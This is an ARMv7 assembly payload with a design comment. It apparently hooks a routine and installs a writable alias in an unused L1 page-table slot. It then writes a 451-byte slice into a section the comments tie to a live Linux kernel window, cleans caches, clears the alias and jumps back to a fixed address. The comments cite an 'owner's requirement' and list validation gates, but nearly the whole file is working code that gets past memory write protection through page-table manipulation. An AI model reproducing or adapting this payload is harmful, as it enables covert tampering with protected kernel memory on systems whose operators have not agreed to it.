/* T-440 alias-route slice payload (ARM state).
 * ONE self-contained invocation per bounded slice:
 *   install alias (STR into the UNUSED slot L1[0x200]) -> PoU/DSB/
 *   TLBIMVA/DSB/ISB -> write the slice through the alias VA ->
 *   PoC clean (DCCIMVAC) by alias MVA -> DSB/ISB -> clear alias
 *   (STR 0 into L1[0x200]) -> same maintenance quintet with the real
 *   ISB (MCR p15,0,Rt,c7,c5,4 - NOT c7,c1,0 ICIALLUIS) ->
 *   read back L1[0x200]==0 (fail -> F1, loud abort).
 * The live Linux-window slot is NEVER stored by this payload (the
 * owner's requirement 3; the built bytes are gated on it).
 *
 * Barrier ordering (derived from C' T-289 §4.3 / T-290 T290-1, and the
 * T-438 decode): STR -> DCCMVAU (descriptor line, PoU) -> DSB ->
 * TLBIMVA (the ALIAS VA, never the live VA) -> DSB -> ISB. DSB/ISB via
 * the CP15 encodings (MCR p15,0,Rt,c7,c10,4 / c7,c5,4) as in T-437
 * (the hint forms F57FF04F/F57FF06F used by C' are the same
 * architectural operations; the decoder gate re-derives whichever is
 * present from the raw fields).
 * PoC clean -> DSB -> ISB, while the alias is still installed.
 * TLBIMVA operand in BOTH maintenance quintets = 0x20000000 (AS).
 * DCCMVAU operand in BOTH = 0x3F004800 (the alias slot VA).
 *
 * REQ (32B) at HDR_VA 0x40E4EAC8 (OBJ0 front gap):
 *   [0]=magic 0x53573433, [4]=PA, [8]=expected stock LIVE slot word,
 *   [12]=451, [16]=slice offset, [20]=slice length,
 *   [24]=slice source VA (PLACE 0x40E4E900 for [0,336), OUT spare
 *        0x40E4EB40 for [336,451)), [28]=0.
 * OUT 0x40E4EB00: +0x20 counter, +0x24 status, +0x28 CPSR save,
 * +0x30 LIVE slot VA (read-only use), +0x34 recorded stock LIVE word
 * (the record the unchanged t437_verify payload checks == REQ+8),
 * +0x38 live section MVA, +0x3C slice dst scratch (dstA alias VA;
 * dead after the clean loop).
 *
 * Pre-write gates (any fail -> E1, NO table write, NO span write):
 * magic, total 451, offset+length<=451, low-12 in {0,0x33E},
 * L1[live]==REQ+8 full word, L1[alias 0x3F004800]==0 full word.
 * (Two T-437 in-payload checks are re-scoped to the driver and are
 * NOT carried here — the layout-B budget forces a choice; each is
 * stated, never silently dropped. The driver still refuses them
 * before any round is armed (check_pa_window / make_req_slice):
 *  (i)  slice straddle (PA+slice end <= section end incl. the 451 B
 *       total straddle) - T-437 had this in-payload; the driver's
 *       check_pa_window refuses pa+451 straddles fail-closed.
 *  (ii) slice length > 0 - the driver's make_req_slice refuses
 *       length<=0 fail-closed; a len==0 round would still install/
 *       clear cleanly and the verify round would refuse F0.
 * The section-window/kernel-span check is driver-side (as in T-437,
 * Appendix C precedent); the payload never sees a straddling PA
 * because the driver refuses to build its REQ.)
 * The alias slot zero check is the requirement-1/3 gate for the
 * table write.
 *
 * Touches r0-r3 + ip + lr (byte scratch / maint return via
 * `adr lr,after` + `bx lr`; lr is scratch in this vehicle, which
 * returns via the tail `ldr pc`, never via lr). Preserves r4-r11 and
 * sp (never touched). Restores r0/r1 and CPSR on exit. No BL.
 * Tail 0x4005B8C4.
 */
    .text
    .arch armv7-a
    .syntax unified
read_start:
    ldr ip, =0x40E4EB00
    str r0, [ip, #0x18]
    str r1, [ip, #0x1C]
    ldr r3, [ip, #0x20]
    add r3, r3, #1
    str r3, [ip, #0x20]
    ldr r2, =0x5A5A0001
    cmp r3, r2
    bne exit_common
    mrs r3, cpsr
    str r3, [ip, #0x28]
    orr r3, r3, #0xC0
    msr cpsr, r3
    ldr r0, =0x40E4EAC8
    ldr r1, [r0]
    ldr r2, =0x53573433
    cmp r1, r2
    bne refuse_e
    ldr r1, [r0, #4]
    ldr r3, [r0, #12]
    movw r2, #451
    cmp r3, r2
    bne refuse_e
    ldr r3, [r0, #20]
    ldr r2, [r0, #16]
    add r3, r2, r3
    movw r2, #451
    cmp r3, r2
    bhi refuse_e
    movw r2, #0xFFF
    and r3, r1, r2
    cmp r3, #0
    beq low12_ok
    movw r2, #0x33E
    cmp r3, r2
    bne refuse_e
low12_ok:
    lsr r2, r1, #20
    lsl r3, r2, #20
    str r3, [ip, #0x38]
    lsl r2, r2, #2
    ldr r3, =0x3F004000
    add r3, r3, r2
    str r3, [ip, #0x30]
    ldr r2, [r3]
    ldr r1, [r0, #8]
    cmp r2, r1
    bne refuse_e
    str r2, [ip, #0x34]
    ldr r3, =0x3F004800
    ldr r2, [r3]
    cmp r2, #0
    bne refuse_e
    /* install alias: L1[0x200] = (idx<<20)|0x15406 = live-identical
     * attributes (base target, AP[2] cleared). r3 already = slotA.
     * maint-ready regs on entry: r3=slotA, r2=AS. */
    ldr r2, [ip, #0x38]
    ldr r1, =0x15406
    orr r1, r2, r1
    str r1, [r3]
    ldr r2, =0x20000000
    adr lr, after_maint1
    b maint
after_maint1:
    /* dstA = AS + (PA - MVA) + off  (AS lives in r2 from maint). */
    ldr r1, [r0, #4]
    ldr r3, [ip, #0x38]
    subs r1, r1, r3
    ldr r2, =0x20000000
    add r1, r1, r2
    ldr r2, [r0, #16]
    add r1, r1, r2
    ldr r2, [r0, #24]
    ldr r3, [r0, #20]
    str r1, [ip, #0x3C]
write_loop:
    ldrb lr, [r2], #1
    strb lr, [r1], #1
    subs r3, r3, #1
    bne write_loop
    /* PoC clean by alias MVA: lines [dst&~63, dst+len). */
    mov r3, r1
    ldr r1, [ip, #0x3C]
    bic r1, r1, #63
clean_loop:
    mcr p15, 0, r1, c7, c14, 1
    add r1, r1, #64
    cmp r1, r3
    blo clean_loop
    mcr p15, 0, r1, c7, c10, 4
    mcr p15, 0, r1, c7, c5, 4
    /* clear alias: L1[0x200] = 0 (maint-ready: r3=slotA, r2=AS). */
    ldr r3, =0x3F004800
    mov r1, #0
    str r1, [r3]
    ldr r2, =0x20000000
    adr lr, after_maint2
    b maint
after_maint2:
    ldr r2, [r3]
    cmp r2, #0
    bne refuse_f1
    mov r3, #1
    b store_status
maint:
    mcr p15, 0, r3, c7, c11, 1
    mcr p15, 0, r3, c7, c10, 4
    mcr p15, 0, r2, c8, c7, 1
    mcr p15, 0, r2, c7, c10, 4
    mcr p15, 0, r2, c7, c5, 4
    bx lr
refuse_e: mov r3, #0xE1
    b store_status
refuse_f1: mov r3, #0xF1
store_status:
    str r3, [ip, #0x24]
exit_tail:
    ldr r3, [ip, #0x28]
    msr cpsr, r3
exit_common:
    ldr r1, [ip, #0x1C]
    ldr r0, [ip, #0x18]
    ldr pc, =0x4005B8C4
